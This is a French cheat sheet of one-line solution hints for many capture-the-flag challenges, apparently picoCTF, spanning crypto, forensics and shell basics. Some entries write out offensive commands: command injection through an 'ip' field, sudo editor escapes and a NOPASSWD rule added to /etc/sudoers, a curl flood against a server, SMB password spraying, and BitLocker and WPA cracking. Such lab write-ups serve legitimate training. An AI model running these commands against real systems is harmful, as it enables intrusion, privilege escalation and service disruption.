- **Crypto · partage de secret modifié** : variante modifiée de Shamir avec MASTER_KEY chifflant le flag en AES-CBC (MSS_ADVANCE Revenge) → interpoler les parts en x=0 modulo le modulus du script pour retrouver MASTER_KEY puis déchiffrer avec l'IV fourni ; interpolation de Lagrange sur `output.txt`.
- **Crypto · treillis NTRU** : clé publique NTRU et polynômes secrets courts (no. no. that's Not TRUe) → construire la base du treillis NTRU et réduire avec LLL ou BKZ pour extraire f, g puis le message ; `fpylll.LLL.reduction(B)`.
- **Crypto · Franklin-Reiter** : deux messages liés linéairement chiffrés avec le même n et petit e (Related Messages) → PGCD des polynômes `x^e-c1` et `(x+delta)^e-c2` modulo n pour isoler le message ; `Poly(..., modulus=n).gcd(...)`.
- **Crypto · DH + XOR d'octets** : valeurs publiques DH fuies et chiffre XORé avec le secret partagé (Shared Secrets) → calculer `g^(ab) mod p`, sérialiser en octets et XORer sur le chiffre ; `bytes(a ^ b for a,b in zip(ct, secret_bytes))`.
- **Crypto · LFSR 8 bits** : LFSR sur huit bits avec sortie dans `output.txt` (shift registers) → énumérer les états initiaux et les taps possibles, générer le keystream et garder le clair lisible ; double boucle sur 256 états et taps.
- **Crypto · Wiener** : paramètres RSA apparemment solides mais exposant privé petit (Small Trouble) → tester les convergentes de e/n, retrouver φ(n) puis p, q et déchiffrer ; `continued_fraction(e/n)` puis `inverse(e, phi)`.
- **Crypto · EXIF / clé privée** : image avec métadonnées et message RSA sans clé publique (StegoRSA) → lire l'EXIF pour extraire la clé privée PEM puis déchiffrer le fichier ; `exiftool <image>` puis `openssl pkeyutl -decrypt -inkey <clé> -in <chiffre>`.
- **Crypto — Timestamped Secrets** : secret lié à un horodatage → générer les timestamps plausibles autour de la période du challenge et tester chacun comme clé ou graine jusqu'à obtenir un déchiffrement lisible (boucle Python `for ts in range(...)`).
- **Crypto — Secure Dot Product** : `remote.py` divulgue un hash de `secret || message` avec un hash de type Merkle-Damgård → attaque d'extension de longueur, conserver l'ordre `extend(données_ajoutées, données_connues, longueur_secret, hash)`, puis utiliser le matériel AES récupéré.
- **Crypto — miniRSA** : ciphertext anormalement petit avec petit exposant → balayer `k` et tester si `c + k*n` est une puissance `e`-ième parfaite (Python : `for k in range(...): r = iroot(c + k*n, e)`).
- **Crypto — AES-ABC** : le source remplace le XOR du CBC par une addition modulo 2^128 → inverser le chaînage en soustrayant le bloc chiffré précédent après déchiffrement (`P_i = D(C_i) - C_{i-1} mod 2^128`).
- **Crypto — b00tl3gRSA3** : RSA avec plusieurs facteurs → factoriser `N` avec Pollard rho, calculer `phi = Π(p_i - 1)` puis `d = e^-1 mod phi`.
- **Forensics — Weird File** : document `.docm` dont la macro VBA contient du base64 → dézipper le OOXML, extraire `vbaProject.bin` avec `olevba`, puis décoder la chaîne base64 récupérée (`olevba weird.docm` puis `base64 -d`).
- **Forensics — Trivial Flag Transfer Protocol** : capture TFTP avec transferts de fichiers → exporter les objets TFTP (ou `tshark -Y tftp`), appliquer ROT13 au texte obtenu puis `steghide extract -sf <fichier>` sur le média résultant.
- **Forensics — Wireshark twoo twooo two twoo...** : requêtes DNS avec sous-domaines encodés → trier les requêtes dans leur ordre réel, concaténer les labels hors suffixe de domaine, puis `base64 -d`.
- **Forensics — tunn3l v1s10n** : fichier reconnu comme BMP mais image tronquée ou illisible → corriger le champ hauteur de l'en-tête BITMAPINFOHEADER avec `xxd`, puis rouvrir l'image.
- **Forensics — Disk, disk, sleuth!** : image disque compressée et réputée simple → `gunzip` puis lancer `srch_strings` ou `strings -n 8` sur le `.dd` avant tout outil lourd.
- **Forensics — Wireshark doo dooo do doo...** : objet HTTP dont le texte semble décalé de 13 lettres → suivre le flux TCP ou exporter l'objet, puis `tr 'A-Za-z' 'N-ZA-Mn-za-m'`.
- **Forensics — Surfing the Waves** : WAV de 2736 échantillons à 2736 Hz avec bruit dans les derniers chiffres → lire les échantillons en Python (`wave`/`struct`), garder les deux derniers chiffres hexadécimaux de chaque valeur et convertir avec `bytes.fromhex()`.
- **Forensics — Sequences** : JPG contenant un archive ZIP à la fin → `binwalk -e dolls.jpg`, dézipper l'entrée extraite et répéter jusqu'à l'image finale.
- **Forensics — Investigative Reversing 2** : BMP encodé avec LSB et binaire fourni → extraire le plan LSB, puis couper la sortie au premier `}` car les octets suivants sont du bruit de pile d'un buffer de 50 octets.
- **Forensics — MacroHard WeakEdge** : `.pptm` dont le rendu ne montre rien → `unzip -l` l'archive OOXML, repérer le fichier de cache embarqué et le lire avec `unzip -p`.
- **Forensics — Disk, disk, sleuth! II** : nom de fichier cible connu dans une image disque → `fls -r <image> | grep <nom>` pour obtenir l'inode, puis `icat <image> <inode>`.
- **Forensics — Milkslap** : image où le canal bleu porte le message → `zsteg -a` puis extraction ciblée du plan bleu LSB (`b1,b,lsb,xy`).
- **Forensics — Very very very Hidden** : pcap de 9,7 Mo contenant une image et un script PowerShell dissimulé dans les 4 bits faibles → exporter l'image, reconstruire les 4 LSB des pixels, puis XORer avec la clé répétée déductible de l'en-tête `powershell`.
- **Forensics — information** : chaînes qui ressemblent à du texte aléatoire → tester `base64 -d` puis ROT13 sur chaque bloc suspect jusqu'à obtenir du texte lisible.
- **Forensics — 19 — So Meta** : consigne sur les métadonnées d'un PNG → `exiftool <image.png>`, puis lire le champ Artist en brut avec `exiftool -b -Artist <image.png>` au lieu de `strings` ou `zsteg`.
- **Forensics — advanced-potion-making** : PNG corrompu → réparer la signature et l'en-tête IHDR avec `xxd`/`pngcheck`, puis passer `zsteg -a` sur le plan LSB.
- **Forensics — scrambled-bytes** : message intercepté dont les octets sont mélangés → retrouver la graine PRNG par petits essais, reproduire `random.shuffle` sur la liste d'indices et appliquer la permutation inverse.
- **Forensics — WPA-ing Out** : capture avec handshake WPA et indice de wordlist → confirmer le handshake avec `tshark -e wlan.fc.type_subtype`, puis `aircrack-ng -w rockyou.txt <capture>`.
- **Forensics — m00nwalk** : WAV contenant un signal SSTV → décoder avec `sstv -d <fichier.wav> -o sortie.png` (QSSTV), puis lire l'image obtenue.
- **Forensics — Eavesdrop** : pcap contenant un mot de passe en clair et un fichier chiffré → extraire la valeur du trafic, puis `openssl des3 -d -salt -in <chiffré> -out <sortie> -pass pass:<REDACTED>`.
- **Forensics — Enhance!** : SVG dont les lettres sont éparpillées dans des `<tspan>` → extraire les nœuds texte dans l'ordre du document avec `xmllint --xpath '//*[local-name()="tspan"]/text()' <fichier.svg>`.
- **Forensics — File types** : fichier dont l'extension ment sur son contenu → répéter `file`, `binwalk`, `unzip` ou `7z x` et identifier chaque couche avant de déballer la suivante (chaîne de 10 formats).
- **Forensics — Investigative Reversing 1** : un binaire et trois images → désassembler avec `objdump -d` pour trouver les offset et l'ordre d'extraction, puis concaténer les fragments prélevés dans les trois images.
- **Forensics — 279 — Lookey here** : énorme fichier texte narratif → lancer `strings -n 8 anthem.flag.txt | grep -i pico` avant de lire le texte, les données utiles étant noyées au milieu du récit.
- **Forensics — m00nwalk2** : SSTV avec indice « plain sight » → décoder l'image SSTV puis examiner le visible, l'OCR et les métadonnées au lieu de chercher une stéganographie cachée.
- **Forensics — Opération Oni** : image disque contenant une clé SSH privée → `fls`/`icat` pour extraire la clé, `chmod 600 <clé>`, puis `ssh -i <clé> <REDACTED>`.
- **Forensics — Opération Orchid** : image disque avec un blob chiffré → localiser l'entrée avec `fls`, l'extraire par `icat`, puis `openssl enc -d -aes-256-cbc ...` avec la clé et le IV retrouvés dans l'image.
- **Forensics — 286 — Packets Primer** : capture fragmentée où `strings` montre des espaces parasites → reconstruire le flux avec `tshark -r capture.pcap -q -z follow,tcp,ascii,0`, puis `tr -d ' '` avant de chercher le format attendu.
- **Forensics — 290 — Redaction gone wrong** : PDF avec caviardage mal appliqué → comparer rendu et couche texte, puis extraire avec `python3 -c "import fitz; print(''.join(p.get_text() for p in fitz.open('<rapport.pdf>')))"` ou `pdftotext`.
- **Forensics — SideChannel** : service distant qui compare un PIN de 8 chiffres avec un délai mesurable → chronométrer chaque tentative avec un script Python `socket`, fixer le chiffre qui fait varier le temps médian, puis passer au suivant (`nc <REDACTED>`).
- **Forensics — shark on wire 1** : multiples payloads UDP → les regrouper par destination avec `tshark -r <capture> -Y udp -T fields -e udp.dstport -e udp.payload` et concaténer les segments de chaque groupe dans l'ordre des trames.
- **Forensics — Sleuthkit Apprentice** : fichier encodé en UTF-16 dans une image disque → `fls` pour trouver l'inode, `icat <image> <inode>`, puis `iconv -f UTF-16LE -t UTF-8`.
- **Forensics — Sleuthkit 301** : question portant sur la taille de la partition Linux → `mmls <image>` pour lire le nombre de secteurs et multiplier par la taille de secteur avant de soumettre la valeur au service.
- **Forensics — 305 — St3g0** : PNG anodin sans flag visible → balayer les combinaisons avec `zsteg -a -v pico.flag.png`, puis extraire la bonne couche avec `zsteg -E "b1,rgb,lsb,xy" pico.flag.png`.
- **Forensics — Torrent Analyze** : pcapng DHT de 64 Mo où seul DHT est en clair → compter les `info_hash` dominants, en déduire le nom du torrent et reconstruire le `.torrent` bencodé associé.
- **Forensics — WebNet0** : capture TLS avec clé RSA fournie → déchiffrer avec `ssldump -r <capture> -k <clé>`, puis lire la session HTTP en clair.
- **Forensics — FindAndOpen** : trace réseau et ZIP protégé → extraire les fragments base64 partiels de la capture, les concaténer, décoder pour obtenir le mot de passe puis `unzip -P <REDACTED> flag.zip`.
- **Forensics — 350 — hideme** : PNG avec avertissement « Trailer data after IEND » et chemins `secret/` dans `strings` → `binwalk -e` pour carver l'archive ZIP concaténée, puis ouvrir l'image extraite car le texte est dessiné en pixels.
- **Forensics — Invisible WORDs** : BMP contenant 2 octets utiles sur 4 → repérer l'en-tête `PK` dans le motif d'octets, ne garder que les deux octets porteurs de chaque groupe de 4, reconstruire le ZIP et `unzip`.
- **Forensics — MSB** : image qui passe l'analyse LSB mais présente des artefacts visuels → visualiser et extraire les plans de poids fort des canaux RGB avec PIL ou stegsolve, puis reconstruire les octets à partir des MSB.
- **Forensics — investigation_encoded_2** : sortie de 56 octets et binaire avec `indexTable` → inverser le Huffman maison en lisant les bornes de bits par symbole et reconstruire le secret à partir de la table d'index.
- **Forensics — 362 — PcapPoisoning** : capture nommée « poisoning » mais un seul paquet contient le marqueur → `tshark -r trace.pcap -Y 'tcp.payload contains "pico"' -T fields -e frame.number -e tcp.payload`, puis `xxd -r -p` ; si fragmenté, utiliser `Follow → TCP Stream`.
- **Forensics — UnforgottenBits** : 4 BMP avec `steghide` et texte AES-256-CBC → extraire de chaque BMP avec le mot de passe <REDACTED>, récupérer sel, clé et IV dans l'image disque, puis `openssl enc -d -aes-256-cbc -K <REDACTED> -iv <REDACTED>`.
- **Forensics — CanYouSee** : fichier dont le champ XMP Attribution URL est une chaîne base64 → `exiftool -b -XMP:AttributionURL <fichier> | base64 -d`.
- **Forensics — Dear Diary** : image MBR à 3 partitions avec 14 occurrences du même nom de fichier → `mmls` pour les offsets, `fls -r -p` pour retrouver les entrées de répertoire fragmentées, puis concaténer les 14 morceaux dans l'ordre.
- **Forensics — endianness-v2** : fichier illisible issu d'un système 32 bits → réécrire le contenu en inversant l'ordre des octets par blocs de 4 avec `data[i:i+4][::-1]`, puis relancer `file`.
- **Forensics — WebNet1** : capture TLS avec clé et JPEG transporté en clair → `ssldump -r <capture> -k <clé>`, puis carver le JPEG dans la sortie avec `binwalk -e` ou `foremost` et l'ouvrir.
- **Forensics — Mob psycho** : APK fourni → `unzip mobpsycho.apk -d apk/`, puis chercher les chaînes hexadécimales dans les ressources et les classes, puis les convertir en texte avec `xxd -r -p`.
- **Forensics — Secret of the Polyglot** : outils donnant des types de fichier contradictoires → `file`, `binwalk` et `exiftool` pour lister chaque format imbriqué, puis carver et ouvrir chaque couche séparément.
- **Forensics — Blast from the past** : JPEG avec 7 tags EXIF anciens et deux services distants → lister les tags avec `exiftool -a -G1 -s`, patcher les valeurs temporelles vers l'époque Unix et soumettre les résultats aux deux services.
- **Forensics — Glory of the Garden** : chaîne lisible après les données JPEG → `strings -n 8 garden.jpg` suffit, sans passer par un décodeur d'image.
- **Forensics — Scan Surprise** : archive dont l'énoncé annonce un flag sous forme d'image → `unzip challenge.zip`, `file *`, puis ouvrir ou OCR les images obtenues au lieu de chercher du texte brut.
- **Forensics — Verify** : service donnant un hash SHA-256 et un script `decrypt.sh` → se connecter avec `ssh <REDACTED>`, déchiffrer le candidat avec le script puis valider par `sha256sum` avant de le considérer comme authentique.
- **Forensics — Bitlocker-1** : image BitLocker de 100 Mo → extraire le hash avec `bitlocker2john`, attaquer avec `john -w rockyou.txt`, puis ouvrir le volume avec `cryptsetup open --type bitlk`.
- **Forensics — Bitlocker-2** : image BitLocker accompagnée d'un dump RAM → chercher dans `memdump.mem` les traces du volume monté avec `strings` ou une signature de système de fichiers, puis carver le contenu déjà déchiffré sans attaquer le mot de passe.
- **Forensics — Event-Viewing** : fichier `.evtx` contenant trois événements avec fragments base64 → dumper les événements avec `evtx_dump.py`, concaténer les fragments dans l'ordre puis `base64 -d`.
- **Forensics — 459 — Ph4nt0m 1ntrud3r** : petites chaînes ASCII base64 terminées par `==` dans des payloads TCP → trier par `frame.time_epoch`, concaténer les charges avec `tshark ... -e tcp.payload` et décoder fragment par fragment en Python ; faire `tr -d '\n'` avant `xxd -r -p`.
- **Forensics — RED** : image rouge apparemment vide → `zsteg -a red.png`, repérer la couche `b1,rgba,lsb`, extraire la chaîne puis la passer à `base64 -d`.
- **Forensics — investigation_encoded_1** : ELF non stripé et sortie de 23 octets → désassembler les fonctions de codage, reconstruire la matrice (longueur, offset) et décoder le flux avec le pool de symboles secret.
- **Forensics — flags are stepic** : image publique soupçonnée de stéganographie → `stepic -d -i <image>` pour décoder le message caché.
- **Forensics — DISKO 1** : image `.dd.gz` → `gunzip` puis `strings -n 8 disko-1.dd`, le flag étant en clair dans l'image.
- **Forensics — DISKO 2** : image avec leurres FAT32 et vraie partition Linux → `mmls <image>` pour identifier la partition Linux, puis `fls -o <offset>` ou `icat` uniquement dessus.
- **Forensics — DISKO 3** : image FAT32 contenant un fichier compressé → lister avec `fls -f fat32`, extraire l'entrée `flag.gz` via `icat`, puis `gunzip`.
- **Forensics — WhitePages** : page texte visuellement vide → compter les codepoints d'espaces Unicode avec Python (`unicodedata.name`), mapper les deux caractères distincts en bits puis regrouper par 8.
- **Forensics — Corrupted file** : fichier cassé de quelques octets → comparer sa signature aux magic bytes attendus, patcher les octets fautifs avec `xxd` puis valider avec `file` ou `pngcheck`.
- **Forensics — 52 — extensions** : fichier appelé `flag.txt` mais dont le contenu est autre chose → `xxd -l 16 flag.txt` pour lire les magic bytes, renommer selon le vrai type et ignorer `zsteg` ou `steghide`.
- **Forensics — Flag in Flame** : `logs.txt` contenant du base64 → `base64 -d logs.txt > out.png`, OCR avec `tesseract`, puis convertir la chaîne hexadécimale lue via `bytes.fromhex()`.
- **Forensics — Hidden in plainsight** : commentaire EXIF contenant du base64 qui donne un second base64 puis un mot de passe → `exiftool -b -Comment <image> | base64 -d` en deux étapes, puis `steghide extract -sf <image> -p <REDACTED>`.
- **Forensics — c0rrupt** : PNG dont les blocs ou CRC sont abîmés → `pngcheck -v` pour localiser le chunk fautif, corriger la signature, l'IHDR ou le CRC dans `xxd`, puis rouvrir l'image.
- **Forensics — Riddle Registry** : PDF bourré de texte incompréhensible mais avec métadonnées → lire le champ Author en base64 via `exiftool -b -Author <fichier.pdf> | base64 -d`.
- **Forensics — Investigative Reversing 4** : 5 BMP avec LSB à partir de l'octet 2019, blocs de 12 octets et 10 caractères par image → désassembler le binaire pour confirmer l'offset, extraire chaque bloc puis assembler les morceaux en ordre inverse.
- **Forensics — B1g_Mac** : ZIP dont les champs extra contiennent des timestamps NTFS → `zipinfo -v`, extraire les bits faibles de chaque timestamp, puis concaténer ces bits en octets avec Python.
- **Forensics — Binary Digits** : fichier uniquement composé de `0` et `1` → regrouper les bits par paquets de 8 et convertir avec `bytes(int(s[i:i+8], 2) for i in range(0, len(s), 8))`.
- **Forensics — Investigative Reversing 0** : binaire fourni avec une image → `objdump -d` pour identifier la transformation « append » et son offset, puis carver la queue du fichier image avec `binwalk` ou `dd`.
- **Forensics — DISKO 4** : image FAT32 avec fichier supprimé → `fls -d -r <image>`, puis `icat <image> <inode>` rapidement avant réécriture des blocs.
- **Forensics — Forensics Git 0** : dépôt git dans une image disque avec objets non compressés → repérer les fichiers sous `.git/objects`, décompresser les flux zlib en Python puis lire le message de commit.
- **Forensics — Forensics Git 1** : historique git avec objet supprimé → après extraction du dépôt, lancer `git fsck --lost-found` et inspecter les commits ou blobs orphelins.
- **Forensics — Forensics Git 2** : routine de suppression interrompue → carver les objets zlib restants dans l'image, les replacer dans `.git/objects`, puis `git fsck` ou `git log --all` pour reconstruire le dépôt.
- **Forensics — 714 — Rogue Tower** : corps de requêtes POST contenant du base64 XORé avec une clé dérivée de l'IMSI → trier par `frame.time_epoch`, extraire `http.file_data`, retrouver l'IMSI via `http.user_agent` ou `udp.port == 55000`, dé-XORer puis `base64 -d`.
- **Forensics — 720 — Timeline 0** : fichier extrait `bcab` qui ressemble à du texte aléatoire sans accolades → `cat bcab | base64 -d ; echo`, puis envelopper le corps obtenu dans le format attendu.
- **Forensics — Timeline 1** : image ext4 de 489 Mo avec timeline → `fls -m -r <image> > body`, filtrer par taille et timestamps pour isoler `/etc/chat`, puis décoder le contenu base64.
- **Forensics — 74 — What Lies Within** : PNG sans indice visuel → `zsteg -a buildings.png`, puis extraire la chaîne complète de la couche `b1,rgb,lsb,xy` avec `zsteg -E 'b1,rgb,lsb,xy' buildings.png` en écartant les faux positifs.
- **Archives imbriquées** : like1000 fournit un .tar empilé 1000 fois → extraire en boucle tant que `file` annonce un tar, puis identifier l'image finale (`while file f | grep -q tar; do ...; done`).
- **Stéganographie LSB** : Investigative Reversing 3 combine un exécutable et un BMP avec des bits utiles après 723 octets et 9 octets par caractère → mesurer la taille sur deux exécutions pour déduire le pas, puis extraire les LSB à partir de l'offset avec zsteg ou un script Python.
- **Champs UDP** : shark on wire 2 code un caractère dans chaque port source (5000 + code ASCII) → lister les ports avec `tshark -r capture.pcap -T fields -e udp.srcport`, soustraire 5000 et convertir en caractères.
- **Slack space ext3** : Pitter, Patter, Platters donne une image de 32 Mo → chercher dans les zones non allouées avec `strings -el` (UTF-16LE), puis inverser l'ordre des octets du fragment extrait.
- **Encodages réversibles** : Obedient Cat annonce un flag « in-the-clear » → essayer `base64 -d` puis ROT13 (`tr 'A-Za-z' 'N-ZA-Mn-za-m'`) sur chaque ligne.
- **Langage exotique** : mus1c fournit des paroles Rockstar → exécuter le fichier avec un interpréteur Rockstar et lire les valeurs ASCII imprimées.
- **Service netcat** : Nice netcat... renvoie 39 nombres décimaux → convertir chaque valeur avec `chr(n)` (le premier vaut 97) via `nc <HOST> <PORT> < /dev/null | python3 -c '...'`.
- **Binaire statique** : Static ain't always noise fournit un exécutable et ltdis.sh → lancer `strings <binaire> | grep <motif>` sans désassembler.
- **Scripts Python fournis** : Python Wrangling indique qu'on invoque un .py comme un programme → lancer `python3 script.py`, lire les invites et fournir les valeurs demandées.
- **Aide intégrée** : Wave a flag donne un ELF sans indication → `chmod +x binaire && ./binaire --help` : le flag est dans le texte d'aide.
- **Complétion shell** : Tab, Tab, Attack demande de naviguer par complétion → taper `ls <préfixe>` puis Tab deux fois pour énumérer les fichiers cachés, puis `cat <fichier>`.
- **SSH sur port haut** : Magikarp Ground Mission échoue en `Connection refused` sans `-p` → `ssh <USER>@<HOST> -p <PORT>` puis `ls`/`cat` sur la machine distante.
- **Hexadécimal vers ASCII** : Lets Warm Up donne un octet 0x70 → `python3 -c "print(bytes.fromhex('70').decode())"` pour obtenir le caractère initial.
- **Dépendance de fichiers** : Codebook demande de lancer code.py à côté de codebook.txt → se placer dans le même répertoire (`cd <dir> && python3 code.py`), sinon le script ne trouve pas son codebook.
- **Décimal vers binaire** : convertme.py affiche un grand entier → récupérer la sortie puis `python3 -c "print(bin(int('<sortie>'))[2:])"`.
- **Syntaxe Python** : fixme1.py casse sur l'indentation → corriger tabs/espaces de façon cohérente, ne pas toucher à str_xor, sauvegarder dans nano avec Ctrl+O puis exécuter `python3 fixme1.py`.
- **Opérateurs Python** : fixme2.py porte sur `=` contre `==` à la ligne 22 → `sed -n '22p' fixme2.py`, remplacer l'affectation par une comparaison (pas par `:=`), puis `python3 fixme2.py`.
- **Évaluation Python** : Glitch Cat parle d'un service qui « glitch » → récupérer l'expression et la faire évaluer par `eval(<expression>)` dans un script local.
- **Hash interactif** : HashingJobApp soumet une chaîne à hasher → répondre avec `hashlib.md5(chaine.encode()).hexdigest()` via `sendline` pwntools dans le délai imparti.
- **Vérificateur de mot de passe** : PW Crack 1 fournit level1.py → lire la comparaison en clair dans le source et utiliser la valeur trouvée (remplacée ici par <REDACTED>) sur le fichier chiffré.
- **Vérificateur de mot de passe** : PW Crack 2 donne level2.py → extraire la valeur comparée depuis le script ou les chaînes (`strings level2.py`), puis soumettre <REDACTED> au checker.
- **MD5 et XOR répété** : PW Crack 3 compare `md5(mot de passe)` à level3.hash.bin → tester des candidats courts, puis déchiffrer le .enc par XOR avec la clé répétée (`bytes(a ^ k[i % len(k)] for i, a in enumerate(data))`).
- **MD5 et XOR répété** : PW Crack 4 compare le hash du niveau 4 au fichier .hash.bin → retrouver le candidat par force brute locale, puis appliquer la même clé répétée au .enc sans réutiliser la valeur (<REDACTED>).
- **MD5 et XOR répété** : PW Crack 5 compare le hash du niveau 5 au fichier .hash.bin → énumérer les candidats, valider le digest, puis XORer le .enc avec la clé retrouvée (<REDACTED>).
- **Exécution directe** : runme.py demande simplement de lancer le script → `python3 runme.py` dans le répertoire téléchargé.
- **XOR dans le source** : Serpentine cache l'expression dans serpentine.py → repérer `str_xor` avec une clé répétée (<REDACTED>) et réévaluer la fonction localement.
- **Archives** : First Find nomme un fichier cible précis → `unzip files.zip -d out && grep -RIl <motif> out`, puis ouvrir le fichier correspondant.
- **Recherche récursive** : Big Zip contient des milliers de fichiers → `unzip -q big-zip-files.zip -d out && grep -RIl <motif> out`, puis ouvrir le seul fichier positif.
- **Netcat basique** : what's a net cat? donne un hôte et un port → `nc <HOST> <PORT> < /dev/null` : le service renvoie directement le contenu.
- **Tâches planifiées** : chrono parle d'automatisation Linux → après SSH, `cat /etc/crontab` et lire les commentaires.
- **Bases sous timeout** : 35 — Based pose trois conversions en environ 45 secondes → automatiser avec pwntools (`from pwn import *`) : parser la question, convertir binaire/octal/hexadécimal, `sendline` la réponse.
- **Privilèges sudo** : Permissions demande de lire un fichier root → `sudo vi`, puis `:!bash` depuis l'éditeur pour obtenir un shell root.
- **Chaînes lisibles** : strings it interdit d'exécuter le binaire → `strings -n 6 <fichier> | grep <motif>`.
- **Base64 imbriqué** : repetitions fournit enc_flag → boucler `base64.b64decode(..., validate=True)` jusqu'à ce que le résultat ne soit plus du base64 valide.
- **Filtre de mots** : Special bloque le spell-checker → découper la chaîne en variables shell et les concaténer (`a=<fragment>; b=<fragment>; printf '%s%s' "$a" "$b"`) pour éviter les mots interdits en clair.
- **Shell sans commandes** : Specialer interdit cat/ls → utiliser le globbing et `$(<chemin)` pour lire un fichier sans invoquer de commande (`printf '%s' $(</???/???/????)`).
- **Pages de manuel** : useless affiche un script calc dans le home → `man useless` après SSH : le flag est dans la documentation, pas dans le code.
- **ASCII hexadécimal** : 390 — ASCII Numbers donne des octets préfixés `0x` → `sed 's/0x//g' | tr -d ' \n' | xxd -r -p` (sinon xxd s'arrête au premier `x`).
- **Opérations binaires interactives** : binhexa demande des calculs sur des bits → se connecter, parser l'opération affichée et répondre avec le résultat calculé en Python.
- **Historique Git** : Blame Game accuse un commit → `git log -p`, repérer le diff qui casse le programme et lire l'auteur du commit fautif.
- **Branches Git** : Collaborative Development parle de fonctionnalités développées en parallèle → `git branch -a && git log --all --oneline --graph`, puis `git show <branche>:<fichier>` pour assembler les parties.
- **Fichier supprimé** : Commitment Issues dit que le flag a été effacé → `git log --all --diff-filter=D --name-only`, puis `git show <commit>^:<chemin>`.
- **Endianness** : endianness fournit flag.c avec des entiers → reconstruire les octets avec `struct.pack('<I', valeur)`, puis décoder en texte (ou inverser l'ordre des bytes).
- **Connexion SSH** : Super SSH donne des identifiants fournis → `ssh <USER>@<HOST> -p <PORT>` puis `cat flag.txt`.
- **Métadonnées Git** : Time Machine cherche une note oubliée → `git log --all --oneline --stat`, puis `git show <commit>` sur les messages les plus anciens.
- **Shell sans lettres** : SansAlpha retire les touches alphabétiques → construire la commande avec du globbing et `$0`/`$(<...)` : `/???/???/????` pour lancer le shell et lire le fichier cible.
- **Bannière SSH** : dont-you-love-banners demande d'abuser du banner root → créer un lien symbolique du fichier de bannière vers `/flag`, puis se reconnecter pour l'afficher.
- **Bissection interactive** : Binary Search propose un service SSH comparant un nombre → automatiser l'envoi de milieux d'intervalles avec pwntools et réduire la plage jusqu'à la valeur acceptée.
- **Rust à corriger** : Rust fixme 1 fournit fixme1.tar.gz → `tar xzf`, corriger les erreurs signalées par `rustc`, puis exécuter le binaire compilé.
- **Emprunts Rust** : Rust fixme 2 parle de borrow → `cargo build`, corriger les erreurs d'ownership (ajouter `&`, `clone()` ou ajuster les durées de vie), puis lancer le programme.
- **Rust à corriger** : Rust fixme 3 fournit fixme3.tar.gz → compiler itérativement avec `cargo build` en corrigeant chaque erreur affichée jusqu'à l'obtention de la sortie.
- **Fiction interactive** : FANTASY CTF est un jeu en terminal → piloter le process avec pwntools, lire chaque sortie et envoyer les commandes suggérées jusqu'à la fin.
- **Tuyaux netcat** : 48 — plumbing envoie un flux continu avec une seule ligne utile → `nc <HOST> <PORT> | grep -a -m1 <motif>` ; `-m1` ferme le tube et termine `nc`.
- **Règles YARA** : YaraRules0x100 soumet une règle à 64 cas de test → itérer via `socat - TCP:<HOST>:<PORT>`, ajuster chaînes et conditions jusqu'à zéro faux positif et zéro faux négatif.
- **Logique commerciale** : flag_shop vend un article à 100000 unités avec 1100 unités de départ → lire le source C et envoyer une quantité négative (complément à deux) pour gonfler le solde avant l'achat.
- **Fragments de logs** : Log Hunt disperse et répète des morceaux → `grep -o <motif> logs/* | sort -u`, dédupliquer puis concaténer les fragments dans l'ordre des lignes.
- **Hexadécimal vers décimal** : Warmed Up donne 0x3D → `python3 -c "print(int('3D',16))"`.
- **Base64** : Bases fournit une chaîne d'alphabet `A-Za-z0-9+/` → `python3 -c "import base64; print(base64.b64decode('<chaine>').decode())"`.
- **Couches d'obfuscation** : 710 — MultiCode empile base64, hexadécimal, URL et ROT13 → appliquer dans l'ordre `b64decode`, From Hex avec délimiteur `None`, `urllib.parse.unquote`, puis `codecs.decode(s, 'rot_13')`.
- **Cassage de hash avec profil** : 712 — Password Profiler fournit userinfo.txt, hash.txt et check_password.py → générer des candidats à partir du profil (`python3 cupp.py -i`), comparer `sha1(candidat.encode()).hexdigest()` au hash, vérifier avec `python3 check_password.py`.
- **Octets bruts sur stdin** : bytemancy 2 lit avec `sys.stdin.buffer` → envoyer les octets exacts via `python3 -c "import sys; sys.stdout.buffer.write(b'<octets>\\n')" | nc <HOST> <PORT>` ou `send` pwntools, jamais `print` d'une chaîne texte.
- **Structure binaire et symboles** : bytemancy 3 demande un payload structuré → vérifier le comportement réel des fonctions avec `objdump -d <binaire> | grep '<symbole>'`, puis packer les champs avec pwntools.
- **Kubernetes Secrets** : 732 — KSECRETS place le flag dans un secret → `kubectl get secret <nom> -o jsonpath='{.data.<cle>}' | base64 -d ; echo` (ne pas décoder deux fois).
- **SMB et version** : 734 — Printer Shares 2 échoue avec hydra en SMBv1 → `nxc smb <HOST> --port <PORT> -u <USER> -p <wordlist> --ignore-pw-decoding`, puis distinguer authentification et droits de lecture.
- **Éditeur sudo** : 735 — SUDO MAKE ME A SANDWICH montre un binaire autorisé dans `sudo -l` → `sudo /bin/emacs <chemin>` ou `sudo emacs -Q -nw`, puis échappement vers un shell pour lire le fichier root.
- **Pièces éparpillées** : 740 — Piece by Piece laisse des morceaux dans le home SSH → `file part*`, `cat part* > out`, puis `binwalk -e out` ou `unzip out` selon le type détecté.
- **Partage SMB avec script debug** : 741 — Printer Shares 3 laisse un script de debug → `smbclient -N -p <PORT> //<HOST>/<partage>`, `recurse ON`, `ls`, puis lire le script pour obtenir le chemin du répertoire « super secure ».
- **Payload exact** : 742 — bytemancy 0 attend une chaîne précise → dériver les caractères avec `chr`/`ord`/`hex` en Python puis `printf 'eee' | nc -q 1 <HOST> <PORT>` (vérifier l'absence de `\\r`).
- **Élévation via nano** : 748 — ABSOLUTE NANO autorise `sudo nano` → `sudo nano /etc/sudoers`, ajouter une règle NOPASSWD pour <USER>, sauvegarder, puis `sudo -i` ou `sudo cat /flag`.
- **Failover** : 756 — Failure Failure annonce un primaire et un backup → saturer le primaire (`seq 1 500 | xargs -P50 -I {} curl -s -o /dev/null http://<HOST>:<PORT>/`), puis `curl -s http://<HOST>:<PORT>/` pour tomber sur le backup.
- **Injection de commande** : 757 — ping-cmd ping une adresse fournie → `curl -s --data-urlencode 'ip=<IP> ; cat flag.txt' http://<HOST>:<PORT>/`, la sortie est renvoyée dans la page.
- **Session SMB nulle** : 759 — Printer Shares parle d'imprimante réseau → `smbclient -N //<HOST>/shares -p <PORT>`, `recurse ON`, `ls`, `get <fichier>` (ne pas oublier le port non standard).
- **Répétition calculée** : 762 — bytemancy 1 attend une chaîne de longueur précise → générer avec Python (`python3 -c "print('e' * <N>)" | nc <HOST> <PORT>`), lire la bannière avant l'envoi et terminer par `\\n`.
- **Confiance dans les métadonnées Git** : 764 — MY GIT n'accepte un push que d'une identité privilégiée → `git config user.name <REDACTED>`, `git config user.email <REDACTED>`, puis committer et pousser flag.txt pour déclencher le hook.
